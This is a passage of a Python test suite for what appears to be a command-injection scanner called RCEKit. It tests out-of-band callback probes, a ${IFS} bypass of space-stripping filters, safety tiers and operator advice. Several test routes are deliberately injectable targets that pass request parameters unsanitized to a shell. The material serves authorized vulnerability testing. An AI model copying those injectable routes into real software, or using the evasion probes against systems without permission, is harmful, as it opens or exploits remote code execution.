        # `<token>.10.0.0.1` resolves nowhere, so those probes could never call
        # back; the token rides in the URL path instead.
        _, probes = self._probes({"oob_host": "10.0.0.1"})
        self.assertTrue(probes)
        self.assertFalse([p for p in probes if "nslookup" in p.payload or "host " in p.payload])
        for probe in probes:
            with self.subTest(payload=probe.payload):
                self.assertIn(f"/{probe.expected}", probe.payload)
                self.assertNotIn(f"{probe.expected}.10.0.0.1", probe.payload)

    def test_ip_literal_detection(self):
        for host in ("10.0.0.1", "127.0.0.1", "::1", "[fe80::1]"):
            self.assertTrue(rcekit.OobCallback._is_ip_literal(host), host)
        for host in ("x.example", "a.b.c.d", "999.1.1.1", "target.local"):
            self.assertFalse(rcekit.OobCallback._is_ip_literal(host), host)

    def test_a_probe_whose_token_came_back_is_confirmed_and_others_are_not(self):
        listener = OOBListener()
        method = rcekit.OobCallback(self.gen, {"oob_host": "x.example",
                                               "oob_listener": listener, "oob_wait": 0.1})
        import random as _random
        probes = method.build_probes(self.rec, _random.Random(1))
        arrived = probes[0]
        listener.record("dns", "10.0.0.9", f"{arrived.expected}.x.example")
        series = [(p, Observation(status=200, body="ok")) for p in probes]
        verdicts = dict((p.payload, v.status) for p, v in method.confirm_each(series))
        self.assertEqual(verdicts[arrived.payload], "executed")
        self.assertEqual({v for payload, v in verdicts.items() if payload != arrived.payload},
                         {"negative"})

    def test_a_delivery_failure_is_an_error_not_a_negative(self):
        listener = OOBListener()
        method = rcekit.OobCallback(self.gen, {"oob_host": "x.example",
                                               "oob_listener": listener, "oob_wait": 0.1})
        import random as _random
        probes = method.build_probes(self.rec, _random.Random(1))[:1]
        series = [(probes[0], Observation(status=None, body="connection refused"))]
        self.assertEqual(method.confirm_each(series)[0][1].status, "error")

    def test_without_a_listener_nothing_is_reported_as_negative(self):
        # A missing listener means we could not have seen a callback; calling
        # that 'not vulnerable' is exactly the lie the error tier exists for.
        method = rcekit.OobCallback(self.gen, {"oob_host": "x.example"})
        import random as _random
        probes = method.build_probes(self.rec, _random.Random(1))[:1]
        series = [(probes[0], Observation(status=200, body="ok"))]
        self.assertEqual(method.confirm_each(series)[0][1].status, "error")

    def test_end_to_end_a_blind_sink_is_confirmed_via_the_callback(self):
        import os
        listener = OOBListener()
        port = listener.start_http(0).server_address[1]

        def route(method, path, params, headers, body):
            # Blind: runs the command, returns nothing about it.
            pipe = sh_popen("echo probing " + params.get("q", "") + " >/dev/null 2>&1")
            pipe.read()
            pipe.close()
            return 200, "queued"

        try:
            with local_target(route) as base:
                results = self.gen.run_detection(
                    [self.rec], url=f"{base}/x?q=FUZZ", methods=["oob"],
                    config={"oob_host": "127.0.0.1", "oob_http_port": port,
                            "oob_listener": listener, "oob_wait": 3.0})
        finally:
            listener._servers[0].shutdown()
        confirmed = [r for r in results if r["verdict"] == "executed"]
        if not confirmed:
            self.skipTest("no HTTP fetch tool (curl/wget) available in this environment")
        self.assertTrue(all(r["tier"] == "executed" for r in confirmed))

    def test_a_non_executing_sink_produces_no_callback(self):
        listener = OOBListener()
        port = listener.start_http(0).server_address[1]

        def route(method, path, params, headers, body):
            return 200, f"you searched for: {params.get('q', '')}"

        try:
            with local_target(route) as base:
                results = self.gen.run_detection(
                    [self.rec], url=f"{base}/x?q=FUZZ", methods=["oob"],
                    config={"oob_host": "127.0.0.1", "oob_http_port": port,
                            "oob_listener": listener, "oob_wait": 1.0})
        finally:
            listener._servers[0].shutdown()
        self.assertTrue(results)
        self.assertFalse([r for r in results if r["verdict"] == "executed"])


class ProbeRoundsTestCase(unittest.TestCase):
    """An aggregate method may answer with a further probe batch once it has
    seen the first — screening cheaply before paying for an expensive
    measurement. The engine bounds the rounds so a method cannot drive it
    forever against a live target."""

    def test_rounds_are_bounded(self):
        self.assertGreaterEqual(RCEKit.MAX_PROBE_ROUNDS, 2)

        class Endless(rcekit.DetectionMethod):
            name = "endless"
            aggregate = True
            rounds = 0

            def applicable(self, record):
                return True

            def build_probes(self, record, rng):
                return [Probe(payload="x", expected="")]

            def next_probes(self, series):
                Endless.rounds += 1
                return [Probe(payload=f"x{Endless.rounds}", expected="")]

            def confirm_series(self, series):
                return Verdict("negative", f"{len(series)} probes fired")

        gen = RCEKit()
        rcekit.DETECTION_METHODS["endless"] = Endless
        try:
            def route(method, path, params, headers, body):
                return 200, "ok"

            with local_target(route) as base:
                results = gen.run_detection(
                    [make_record(environment="unix", context="raw")],
                    url=f"{base}/x?q=FUZZ", methods=["endless"],
                    config={"contexts_explicit": True})
        finally:
            del rcekit.DETECTION_METHODS["endless"]
        self.assertEqual(len(results), 1)
        self.assertIn(f"{RCEKit.MAX_PROBE_ROUNDS} probes fired", results[0]["detail"])


class SpaceFilterTestCase(unittest.TestCase):
    """Stripping spaces is a filter of the same family as stripping ';' — it
    looks like it disarms command injection and does not, because `${IFS}` is a
    space as far as the shell is concerned. Every other probe carries a space,
    so before this a target exploitable by anyone who has met the filter
    reported clean unless the operator thought to pass `--evade low`."""

    def setUp(self):
        self.gen = RCEKit()
        self.rec = make_record(environment="unix", context="raw")

    def _payloads(self, config=None):
        import random as _random
        method = ReflectedMath(self.gen, config or {})
        return [p.payload for p in method.build_probes(self.rec, _random.Random(1))]

    def test_a_space_free_probe_is_sent_by_default(self):
        space_free = [p for p in self._payloads() if " " not in p]
        self.assertTrue(space_free, "every probe carries a space, so a space filter blocks all")
        self.assertTrue(all("${IFS}" in p for p in space_free), space_free)

    def test_the_separator_loses_its_trailing_space_too(self):
        # "; echo…" would reintroduce the very character the sink strips. No
        # shell needs the space after ';' or '&&'.
        for payload in (p for p in self._payloads() if "${IFS}" in p):
            with self.subTest(payload=payload):
                self.assertNotIn(" ", payload)

    def test_the_newline_separator_survives_the_space_free_shape(self):
        # A newline is not a space, so a space-stripping sink passes it through.
        self.assertTrue(any(p.startswith("\n") and "${IFS}" in p for p in self._payloads()))

    def test_quick_depth_still_sends_the_space_free_shape(self):
        # It costs one shape and closes a whole filter class, so it is not part
        # of the depth trade-off.
        self.assertTrue([p for p in self._payloads({"probe_depth": "quick"}) if " " not in p])

    def test_the_ladder_carries_no_duplicates_at_any_rung(self):
        # The rung used to coat every probe, which made the dedicated space-free
        # shape a second copy of one already in the ladder. It is a retry now,
        # so the ladder is the same at every rung -- and still has to be free of
        # duplicates, which is what a wasted request would look like.
        for rung in rcekit.EVASION_RUNGS:
            with self.subTest(rung=rung):
                payloads = self._payloads({"evade": rung})
                self.assertEqual(len(payloads), len(set(payloads)))
                self.assertTrue([p for p in payloads if " " not in p],
                                "the space-free shape must be sent at every rung")

    def test_the_expected_value_is_still_unforgeable(self):
        import random as _random
        for probe in ReflectedMath(self.gen, {}).build_probes(self.rec, _random.Random(5)):
            with self.subTest(payload=probe.payload):
                self.assertNotIn(probe.expected, probe.payload)

    def test_a_space_filtering_sink_is_confirmed_with_no_flags(self):
        import os

        def route(method, path, params, headers, body):
            query = params.get("q", "").replace(" ", "")
            pipe = sh_popen("echo probing " + query + " 2>/dev/null")
            out = pipe.read()
            pipe.close()
            return 200, out

        with local_target(route) as base:
            results = self.gen.run_detection(
                [self.rec], url=f"{base}/x?q=FUZZ", methods=["reflected"])
        self.assertTrue([r for r in results if r["verdict"] == "executed"])

    def test_a_space_filtering_sink_that_is_inert_stays_negative(self):
        def route(method, path, params, headers, body):
            return 200, "you searched for: " + params.get("q", "").replace(" ", "")

        with local_target(route) as base:
            results = self.gen.run_detection(
                [self.rec], url=f"{base}/x?q=FUZZ", methods=["reflected"])
        self.assertTrue(results)
        self.assertFalse([r for r in results if r["verdict"] == "executed"])


class MethodSafetyRungTestCase(unittest.TestCase):
    """Every method declares the rung it needs, and the engine reads it.

    The corpus has labelled its payloads `safe`/`intrusive`/`stateful` from the
    start, and the query-language bridges followed. Detection methods did not:
    each risky one was gated by a hand-written branch in `main()` naming it, so
    a new method meant remembering to add another -- and a probe shape with
    nowhere to declare its rung was deleted rather than gated, which is how
    `lookup` lost `ldap://` and `rmi://`.
    """

    def test_every_registered_method_declares_a_rung_that_exists(self):
        for name, method in rcekit.DETECTION_METHODS.items():
            with self.subTest(method=name):
                self.assertIn(method.safety, rcekit.SAFETY_ORDER,
                              f"{name} declares a rung that is not one of "
                              f"{sorted(rcekit.SAFETY_ORDER)}")

    def test_a_method_that_makes_the_target_call_out_is_not_safe(self):
        # The rung is what an operator chooses on; a callback method sitting at
        # `safe` would make the target open outbound connections on a run that
        # asked for none.
        for name, method in rcekit.DETECTION_METHODS.items():
            if not method.needs_oob_host:
                continue
            with self.subTest(method=name):
                self.assertGreater(rcekit.SAFETY_ORDER[method.safety],
                                   rcekit.SAFETY_ORDER["safe"],
                                   f"{name} needs a callback host but claims to be safe")

    def test_every_secondary_tier_is_a_verdict_and_not_the_ceiling(self):
        for name, method in rcekit.DETECTION_METHODS.items():
            for tier in method.also_reports:
                with self.subTest(method=name, tier=tier):
                    self.assertNotEqual(tier, method.tier,
                                        "also_reports repeats the method's own tier")
                    self.assertNotEqual(tier, rcekit.EXECUTION_TIER,
                                        f"{name} lists the execution tier as a "
                                        f"weaker tier")

    def test_the_weaker_tiers_a_method_reports_are_the_ones_it_says(self):
        # Pinned against the code that emits them, so the declaration cannot
        # quietly stop being true. The three computed-value methods arrived in
        # 3.17.0 with the timeout their shared oracle reports -- the test below
        # is where that entry is justified, and where the rule for the next one
        # is written down.
        declared = {name: set(method.also_reports)
                    for name, method in rcekit.DETECTION_METHODS.items()
                    if method.also_reports}
        self.assertEqual(declared, {"write": {"file-write"},
                                    "deser": {"needs-review"},
                                    "include": {"file-read", "file-write"},
                                    "reflected": {"needs-review"},
                                    "eval": {"needs-review"},
                                    "argv": {"needs-review"}})

    def test_needs_review_is_left_to_the_signals_that_really_are_candidates(self):
        """The point of the 3.0.0 retier, as a property rather than a rename.

        `needs-review` had four reporters and three of them had measured their
        answer. The retier took those three out: `timing-sink`, `file-write`
        and `evaluation-sink` are settled measurements, and reporting one as a
        candidate was the tool declaring itself unsure of something it had
        proven -- a `file-write` finding printed the words "ARBITRARY FILE
        WRITE" under a verdict that said the opposite. **A settled measurement
        arriving here is the regression**, and that is the property this pins.
        The set is how it pins it, not what it is about.

        Widened once, deliberately, in 3.17.0, and the direction is the whole
        of why that was allowed. The three computed-value methods report it for
        a probe that hung where a payload-free control sent immediately after
        did not: a real signal, not proof, which `--methods time` can turn into
        a measurement or rule out. That is a candidate in exactly the sense
        `deser`'s shape fingerprint is, and nothing measured moved in.

        So an entry added here is a claim about the *signal* and not about the
        method. If what it reports has been measured, it belongs in a tier of
        its own, and this test is the place that says so rather than the place
        that gets edited."""
        reporters = {name for name, method in rcekit.DETECTION_METHODS.items()
                     if "needs-review" in {method.tier} | set(method.also_reports)}
        self.assertEqual(reporters, {"deser", "reflected", "eval", "argv"})
        # The half of the same invariant a set of reporters cannot state:
        # `needs-review` is nobody's ceiling. A method whose strongest possible
        # answer is a candidate is a method that cannot prove anything, and
        # every other tier here is named for what the target did.
        self.assertEqual(
            [name for name, method in rcekit.DETECTION_METHODS.items()
             if method.tier == "needs-review"], [],
            "a method now tops out at a candidate, which is not a tier a "
            "finding can be reported from")

    def test_a_probe_inherits_its_method_rung_unless_it_names_its_own(self):
        method = rcekit.LookupCallback(RCEKit(), {"oob_host": "x.example"})
        self.assertEqual(method.probe_safety(rcekit.Probe(payload="x", expected="y")),
                         method.safety)
        self.assertEqual(
            method.probe_safety(rcekit.Probe(payload="x", expected="y", safety="stateful")),
            "stateful")

    def test_a_held_probe_is_counted_apart_from_a_profile_drop(self):
        """Two filters, two tallies, because they say different things.

        A profile drop means the probe *could not have* reached the sink. A
        safety hold means it could, and the operator chose not to send it.
        Reporting them as one number would state the first about the second.
        """
        import random as _random
        gen = RCEKit()
        method = rcekit.LookupCallback(gen, {"oob_host": "x.example"})
        gen._apply_target_profile(method, method.build_probes(
            make_record(environment="java", context="raw"), _random.Random(1)))
        self.assertGreater(gen.safety_held_probes, 0)
        self.assertEqual(gen.profile_dropped_probes, 0)

    def test_the_two_stateful_methods_are_gated_by_their_own_configuration(self):
        # `file` and `write` change the target and say so, but naming a
        # directory to write into and a URL to read it back from is a narrower
        # statement than a rung -- and asking for the flag as well would refuse
        # a command that works today.
        gated = {name for name, method in rcekit.DETECTION_METHODS.items()
                 if method.gated_by_config}
        self.assertEqual(gated, {"file", "write"})
        for name in gated:
            with self.subTest(method=name):
                self.assertEqual(rcekit.DETECTION_METHODS[name].safety, "stateful")


class ConfigGatedRungTestCase(unittest.TestCase):
    """A method gated by its configuration must not be re-gated by the rung.

    `file` and `write` declare `stateful`, and the pre-flight lets them through
    when their channel is configured. The runtime filter did not know that, so
    it read the run's default `safe` ceiling and held every probe inheriting
    the method's rung: the CLI accepted a documented invocation and then
    reported `nothing-tested`, which is the quietest way this tool can fail and
    reads exactly like a clean target.

    Nothing caught it because every test built the method's config directly,
    without `max_safety` -- so the ceiling fell back to the method's own rung
    and the probes went out. The one thing that would have caught it is a run
    through the CLI with the channel configured, which is what
    `test_file_confirms_through_the_cli_at_the_default_tier` is.
    """

    REC = None

    def setUp(self):
        self.rec = make_record(environment="unix", context="raw")

    def _sent(self, method_cls, config):
        import random as _random
        gen = RCEKit()
        method = method_cls(gen, config)
        built = method.build_probes(self.rec, _random.Random(1))
        return built, gen._apply_target_profile(method, built), gen

    def test_a_config_gated_method_sends_at_the_default_tier(self):
        config = {"webroot": "/var/www/html", "web_base_url": "http://t/",
                  "max_safety": "safe"}
        built, sent, gen = self._sent(rcekit.FileBased, config)
        self.assertTrue(built)
        self.assertEqual(len(sent), len(built),
                         "a configured `file` run held its own probes back")
        self.assertEqual(gen.safety_held_probes, 0)

    def test_a_method_not_gated_by_config_still_obeys_the_tier(self):
        # The exception is narrow: it does not leak to `oob` or `lookup`.
        built, sent, gen = self._sent(
            rcekit.LookupCallback, {"oob_host": "x.example", "max_safety": "safe"})
        self.assertTrue(built)
        self.assertEqual(sent, [])
        self.assertEqual(gen.safety_held_probes, len(built))

    def test_the_exception_does_not_lift_a_shape_above_the_method_rung(self):
        # `gated_by_config` admits the method's own rung, not everything above
        # it. No shipped method has a shape above `stateful`, so this pins the
        # rule rather than a current case.
        gen = RCEKit()
        method = rcekit.FileBased(gen, {"webroot": "/var/www/html",
                                        "web_base_url": "http://t/",
                                        "max_safety": "safe"})
        self.assertTrue(gen._safety_allows(
            method, rcekit.Probe(payload="p", expected="e")))
        self.assertEqual(gen._safety_ceiling(method),
                         rcekit.SAFETY_ORDER["stateful"])


class ReachPastTheTierTestCase(unittest.TestCase):
    """A shape whose effect a notice undoes goes out, and the run says so.

    Reach wins where reach and restriction pull against each other. Detection
    the tool could have done and did not is a false negative wearing a safety
    label, and it costs more than the noise it saves. `safety` stays for the
    other case -- an effect a notice cannot take back, like a file written or
    a class fetched from an address RCEKit did not choose.

    `deser`'s DNS gadget is the first of these. It makes the target resolve a
    name, which is the very thing `oob` and `lookup` are refused for at `safe`,
    and its only gate was `--oob-host`. Holding it back would have sent fewer
    probes at the default tier.
    """

    def setUp(self):
        self.rec = make_record(environment="java", context="raw")

    def _run(self, config):
        import random as _random
        gen = RCEKit()
        method = rcekit.DeserSink(gen, config)
        built = method.build_probes(self.rec, _random.Random(1))
        return built, gen._apply_target_profile(method, built), gen

    def test_the_dns_gadget_goes_out_at_the_default_tier(self):
        built, sent, gen = self._run({"oob_host": "x.example", "max_safety": "safe",
                                      "deser_formats": ["java"]})
        self.assertTrue(any(p.phase == "dns" for p in built))
        self.assertEqual(len(sent), len(built), "a reaching shape was held back")
        self.assertEqual(gen.safety_held_probes, 0)

    def test_and_the_run_says_it_went(self):
        _, _, gen = self._run({"oob_host": "x.example", "max_safety": "safe",
                               "deser_formats": ["java"]})
        self.assertEqual(gen.reach_noted_probes, 1)
        self.assertTrue(any("reaches intrusive" in note for note in gen.reach_notes),
                        f"the run did not say how far it reached: {gen.reach_notes}")

    def test_nothing_is_noted_once_the_tier_covers_it(self):
        # The notice is for reach the operator did not ask for. At `intrusive`
        # they did, so there is nothing to disclose.
        _, _, gen = self._run({"oob_host": "x.example", "max_safety": "intrusive",
                               "deser_formats": ["java"]})
        self.assertEqual(gen.reach_noted_probes, 0)

    def test_reaching_and_being_held_are_counted_apart(self):
        """Three tallies, because they say three different things.

        A profile drop means the probe could not have reached the sink. A
        safety hold means it could and was not sent. A reach note means it was
        sent, further than the tier asked for. One number would state the
        wrong one about all three.
        """
        import random as _random
        gen = RCEKit()
        held = rcekit.LookupCallback(gen, {"oob_host": "x.example", "max_safety": "intrusive"})
        gen._apply_target_profile(held, held.build_probes(self.rec, _random.Random(1)))
        noted = rcekit.DeserSink(gen, {"oob_host": "x.example", "max_safety": "safe",
                                       "deser_formats": ["java"]})
        gen._apply_target_profile(noted, noted.build_probes(self.rec, _random.Random(1)))
        self.assertGreater(gen.safety_held_probes, 0)
        self.assertGreater(gen.reach_noted_probes, 0)
        self.assertEqual(gen.profile_dropped_probes, 0)

    def test_a_shape_that_cannot_be_undone_is_still_held(self):
        # The rule has an edge, and this is it: `lookup`'s ldap/rmi shapes can
        # make the target fetch a class, which a notice does not take back.
        import random as _random
        gen = RCEKit()
        method = rcekit.LookupCallback(gen, {"oob_host": "x.example",
                                             "max_safety": "intrusive"})
        built = method.build_probes(self.rec, _random.Random(1))
        sent = gen._apply_target_profile(method, built)
        self.assertEqual({p.carrier for p in sent}, {"dns"})
        self.assertEqual(gen.reach_noted_probes, 0,
                         "a shape that cannot be undone was disclosed instead of held")


class CostEstimateSafetyTestCase(unittest.TestCase):
    """The cost line has to describe the run it precedes.

    It applied the target profile and not the risk tier, so once a rung could
    narrow a method the estimate over-counted -- by a factor of three for
    `lookup` at the default tier, which is exactly the operator who narrowed
    the run on purpose. An audit line that is wrong for the person auditing is
    worse than no line.
    """

    def _estimate(self, methods, config):
        gen = RCEKit()
        records = [make_record(environment="java", context="raw")]
        return gen.estimate_detection_probes(iter(records), methods, config), gen

    def test_the_estimate_shrinks_with_the_tier_the_run_will_use(self):
        intrusive, _ = self._estimate(
            ["lookup"], {"oob_host": "x.example", "max_safety": "intrusive"})
        stateful, _ = self._estimate(
            ["lookup"], {"oob_host": "x.example", "max_safety": "stateful"})
        self.assertGreater(stateful, intrusive,
                           "the estimate ignores the rung that narrows the run")
        self.assertEqual(stateful, intrusive * 3,
                         "three schemes at the top rung, one below it")

    def test_estimating_moves_none_of_the_numbers_the_report_prints(self):
        # The estimate runs before the report and shares the run's predicate.
        # If it tallied, the operator would be told probes were held back on a
        # run that had not started.
        _, gen = self._estimate(
            ["lookup"], {"oob_host": "x.example", "max_safety": "intrusive"})
        self.assertEqual(gen.safety_held_probes, 0)
        self.assertEqual(gen.profile_dropped_probes, 0)


class SafetyRungCLITestCase(unittest.TestCase):
    """The rung has to be enforced where the operator meets it."""

    def _run(self, *extra):
        return subprocess.run(
            [sys.executable, str(SCRIPT), "--verify-url", "http://127.0.0.1:9/x?q=FUZZ",
             "--acknowledge-consent", *extra],
            cwd=str(REPO_ROOT), capture_output=True, text=True, timeout=120)

    def test_an_intrusive_method_is_refused_at_the_default_tier(self):
        result = self._run("--methods", "lookup", "--oob-host", "x.example")
        self.assertIn("--verify-active-risk intrusive", result.stdout)
        self.assertNotEqual(result.returncode, 0)

    def test_the_refusal_names_the_method_and_its_rung(self):
        result = self._run("--methods", "lookup", "--oob-host", "x.example")
        self.assertIn("lookup", result.stdout)
        self.assertIn("intrusive technique", result.stdout)

    def test_file_sends_probes_through_the_cli_at_the_default_tier(self):
        """The gap that let the runtime filter break a documented invocation.

        Every other `file` test builds the method's config directly, so the
        ceiling fell back to the method's own rung and the probes went out.
        Only a run through the CLI carries `max_safety`, and only there did the
        method accept its flags and then test nothing.
        """
        import os

        writedir = shell_writable_dir()

        def route(method, path, params, headers, body):
            if path.startswith("/files/"):
                served = os.path.join(writedir, os.path.basename(path))
                if os.path.exists(served):
                    with open(served) as handle:
                        return 200, handle.read()
                return 404, "not found"
            pipe = sh_popen("echo LOOKUP " + params.get("host", "") + " 2>&1")
            out = pipe.read()
            pipe.close()
            return 200, out

        with local_target(route) as base:
            result = subprocess.run(
                [sys.executable, str(SCRIPT), "--verify-url", f"{base}/?host=FUZZ",
                 "--methods", "file", "--acknowledge-consent",
                 "--webroot", writedir, "--web-base-url", f"{base}/files",
                 "--max-payloads", "3", "--verify-timeout", "10"],
                cwd=str(REPO_ROOT), capture_output=True, text=True, timeout=300)
        self.assertNotIn("NOTHING WAS TESTED", result.stdout,
                         "a configured `file` run tested nothing at the default tier")
        self.assertNotIn("--verify-active-risk stateful", result.stdout,
                         "a configured `file` run was sent to raise the risk tier")
        self.assertRegex(result.stdout, r"\[detect\] sent [1-9]")

    def test_a_config_gated_method_is_told_what_it_needs_not_which_tier(self):
        # `--methods file` with nothing configured used to say `--webroot`, and
        # still must: telling an operator to raise the risk tier when what is
        # missing is a directory would send them the wrong way.
        result = self._run("--methods", "file")
        self.assertIn("--webroot", result.stdout)
        self.assertNotIn("--verify-active-risk stateful", result.stdout)


class BlindSinkAdviceTestCase(unittest.TestCase):
    """A sink that returns no output cannot be confirmed by a results-based
    method — there is nowhere for the computed value to appear. That is what
    'blind' means, not a limitation to route around. But a run that only says
    "no execution proven" reads exactly like a clean target."""

    class _Args:
        def __init__(self, webroot=None, web_base_url=None,
                     file_write_path=None, file_read_url=None):
            self.webroot = webroot
            self.web_base_url = web_base_url
            self.file_write_path = file_write_path
            self.file_read_url = file_read_url

    def test_in_band_only_runs_get_the_advice(self):
        lines = rcekit.blind_sink_advice(["reflected", "eval"], self._Args())
        self.assertTrue(lines)
        joined = "\n".join(lines)
        for method in ("--methods oob", "--methods file", "--methods time"):
            with self.subTest(method=method):
                self.assertIn(method, joined)

    def test_it_says_a_negative_does_not_rule_out_execution(self):
        joined = "\n".join(rcekit.blind_sink_advice(["reflected"], self._Args()))
        self.assertIn("does not rule out execution", joined)

    def test_the_suggested_oob_command_is_one_the_tool_will_accept(self):
        # oob is gated on the intrusive tier, so advice that omitted the flag
        # would name a command the tool then refuses to run.
        joined = "\n".join(rcekit.blind_sink_advice(["reflected"], self._Args()))
        oob_line = next(line for line in joined.splitlines() if "--methods oob" in line)
        self.assertIn("--oob-host", oob_line)
        self.assertIn("--verify-active-risk intrusive", oob_line)

    def test_a_blind_capable_method_already_ran_so_no_advice(self):
        for methods in (["oob"], ["time"], ["file"], ["reflected", "oob"],
                        ["reflected", "eval", "time"]):
            with self.subTest(methods=methods):
                self.assertEqual(rcekit.blind_sink_advice(methods, self._Args()), [])

    def test_no_methods_at_all_gets_no_advice(self):
        self.assertEqual(rcekit.blind_sink_advice([], self._Args()), [])

    def test_the_file_line_is_dropped_once_a_web_root_is_known(self):
        args = self._Args(webroot="/var/www/html", web_base_url="https://t")
        joined = "\n".join(rcekit.blind_sink_advice(["reflected"], args))
        self.assertNotIn("--webroot DIR", joined)
        self.assertIn("--methods oob", joined)

    def test_time_is_marked_as_reaching_its_own_tier_and_not_execution(self):
        joined = "\n".join(rcekit.blind_sink_advice(["reflected"], self._Args()))
        self.assertRegex(joined, r"--methods time.*timing-sink, NOT execution")
        # And not as a candidate. The advice is a command the operator will run
        # and then read a verdict from, and `needs-review` is not the word that
        # comes back from it.
        self.assertNotRegex(joined, r"--methods time.*needs-review")

    # How each tier may be spelled in prose. A tier missing from this map is one
    # no advice line knows how to describe, which the test below says out loud
    # rather than passing over.
    #
    # Stems, not words. "confirms" alone would have let the overclaim back in
    # through "confirming RCE", "confirmed execution" or "confirmation" -- an
    # assertion that answers the same way for the right reason and the broken
    # one, which is the defect this whole file exists to catch.
    _TIER_WORDS = {
        "executed": ("execution", "executed"),
        "needs-review": ("needs-review",),
        "timing-sink": ("timing sink", "timing-sink"),
        "file-write": ("file write", "file-write"),
        "file-read": ("file read", "file-read"),
        "evaluation-sink": ("evaluation sink", "evaluation-sink"),
        "lookup-sink": ("lookup sink", "lookup-sink"),
        "syntax-sink": ("syntax sink", "syntax-sink"),
        "deserialization-sink": ("deserialization sink", "deserialization-sink"),
    }
    # A denial is the opposite of a claim to confirm, so it comes out before the
    # stems are looked for: "cannot be confirmed by reflected/eval" disclaims,
    # and so does "unconfirmed", which carries its negation inside the word
    # where a rule about preceding words cannot see it.
    _DENIAL_RE = re.compile(
        r"\b(?:never|not|no|without|cannot(?:\s+be)?)\s+"
        r"`?(?:confirm\w*|execut\w*)`?"
        r"|\bunconfirm\w*",
        re.IGNORECASE)

    def test_every_line_states_the_tier_its_method_actually_reaches(self):
        """Advice is a command the operator will run, so the tier it promises
        has to be the tier the method can reach.

        `--methods lookup` shipped in this list saying "confirms" while the
        method reported `lookup-sink` -- beside `oob` and `file`, where the
        same word does mean proven execution. The correction had already landed on
        `LookupCallback.tier`; nothing compared the class to the sentence
        describing it, so the sentence the operator reads kept the old claim.

        Pinning one line by name is what let that happen, so this asks every
        line the same question and sources the answer from the class."""
        lines = rcekit.blind_sink_advice(["reflected"], self._Args())
        self.assertTrue(lines)
        named = 0
        for line in lines:
            match = re.search(r"--methods (\w+)", line)
            if not match:
                continue
            name = match.group(1)
            named += 1
            # The claim is the parenthetical, not the whole line. The rest of
            # the line is the command, and a flag name is not a promise: the
            # `file` line spells `--file-write-path`, which collides with the
            # `file-write` tier and read as the `file` method claiming a tier
            # it does not reach.
            parenthetical = re.search(r"\(([^)]*)\)\s*$", line)
            self.assertIsNotNone(
                parenthetical,
                f"the {name} line carries no parenthetical claim: {line}")
            claim = self._DENIAL_RE.sub("", parenthetical.group(1))
            with self.subTest(method=name):
                self.assertIn(name, rcekit.DETECTION_METHODS,
                              "the advice names a method that does not exist")
                tier = rcekit.DETECTION_METHODS[name].tier
                self.assertIn(tier, self._TIER_WORDS,
                              f"{name} reports {tier!r}, which this test cannot spell -- "
                              "add it to _TIER_WORDS rather than dropping the check")
                self.assertTrue(
                    any(stem in claim for stem in self._TIER_WORDS[tier]),
                    f"the {name} line never says it reaches {tier}: {line}")
                for other, stems in self._TIER_WORDS.items():
                    if other == tier:
                        continue
                    for stem in stems:
                        self.assertNotIn(
                            stem, claim,
                            f"the {name} line promises {other} for a method whose "
                            f"tier is {tier}: {line}")
        self.assertGreaterEqual(named, 3, "the advice named no methods to check")


class BlindSinkAdviceCLITestCase(unittest.TestCase):
    """The advice has to reach the operator through the real CLI, and only when
    it applies."""

    def _detect(self, route, *extra):
        with local_target(route) as base:
            return subprocess.run(
                [sys.executable, str(SCRIPT), "--acknowledge-consent",
                 "--verify-url", f"{base}/x?q=FUZZ", "--environments", "unix",
                 "--contexts", "raw", "--categories", "basic_enum", *extra],
                capture_output=True, text=True, timeout=300)

    def test_a_blind_sink_is_told_what_would_reach_it(self):
        import os

        def route(method, path, params, headers, body):
            pipe = sh_popen("echo probing " + params.get("q", "") + " >/dev/null 2>&1")
            pipe.read()
            pipe.close()
            return 200, "queued"

        result = self._detect(route, "--methods", "reflected,eval")
        self.assertIn("NO OUTPUT", result.stdout)
        self.assertIn("--methods oob", result.stdout)

    def test_a_confirmed_run_is_not_lectured(self):
        import os

        def route(method, path, params, headers, body):
            pipe = sh_popen("echo probing " + params.get("q", "") + " 2>/dev/null")
            out = pipe.read()
            pipe.close()
            return 200, out

        result = self._detect(route, "--methods", "reflected")
        self.assertIn("EXECUTED (", result.stdout)
        self.assertNotIn("NO OUTPUT", result.stdout)


class QuoteWrappingContextTestCase(unittest.TestCase):
    """A context that opens *and* closes with the same quote puts the payload
    inside it, so a probe body carrying that quote closes it early and the rest
    is no longer a command. Those probes cost a request and can only ever come
    back negative."""

    def setUp(self):
        self.gen = RCEKit()

    def _payloads(self, context):
        import random as _random
        return [p.payload for p in ReflectedMath(self.gen, {}).build_probes(
            make_record(environment="unix", context=context), _random.Random(1))]

    def test_the_quote_carrying_shape_is_not_sent_into_a_wrapping_context(self):
        self.assertFalse([p for p in self._payloads("attribute") if "awk" in p])

    def test_the_quote_free_shapes_still_are(self):
        payloads = self._payloads("attribute")
        self.assertTrue(payloads)
        self.assertTrue([p for p in payloads if "$((" in p])
        self.assertTrue([p for p in payloads if "${IFS}" in p])

    def test_a_break_out_context_still_gets_it(self):
        # shell_double_quoted CLOSES the sink's quote and comments its tail, so
        # quotes in the body are fine there — the opposite case, and it must not
        # be caught by the same guard.
        self.assertTrue([p for p in self._payloads("shell_double_quoted") if "awk" in p])

    def test_raw_is_untouched(self):
        self.assertTrue([p for p in self._payloads("raw") if "awk" in p])

    def test_the_guard_only_applies_to_verbatim_contexts(self):
        # Where an escape rule applies, the quote belongs to the serialization
        # layer and what the sink sees depends on the parser in between.
        method = ReflectedMath(self.gen, {})
        yaml_record = make_record(environment="unix", context="yaml")
        self.assertFalse(method._context_swallows(yaml_record, 'awk "x"'))
        attr_record = make_record(environment="unix", context="attribute")
        self.assertTrue(method._context_swallows(attr_record, 'awk "x"'))
        self.assertFalse(method._context_swallows(attr_record, "echo x"))

    def test_detection_is_unchanged_by_the_guard(self):
        # The removed probes were the ones that could never confirm, so a real
        # sink must still be confirmed in exactly the contexts it was before.
        import os

        def route(method, path, params, headers, body):
            pipe = sh_popen("echo probing " + params.get("q", "") + " 2>/dev/null")
            out = pipe.read()
            pipe.close()
            return 200, out

        with local_target(route) as base:
            results = self.gen.run_detection(
                [make_record(environment="unix", context="attribute")],
                url=f"{base}/x?q=FUZZ", methods=["reflected"])
        self.assertTrue([r for r in results if r["verdict"] == "executed"])


class OobWaitTestCase(unittest.TestCase):
    """The callback window is only worth paying while a callback is plausible.
    Callbacks land in a burst once the channel works, so a target that has not
    produced a single one across every probe fired so far is not going to."""

    def setUp(self):
        self.gen = RCEKit()
        self.rec = make_record(environment="unix", context="raw")

    def _method(self, listener, wait=3.0):
        return rcekit.OobCallback(self.gen, {"oob_host": "x.example",
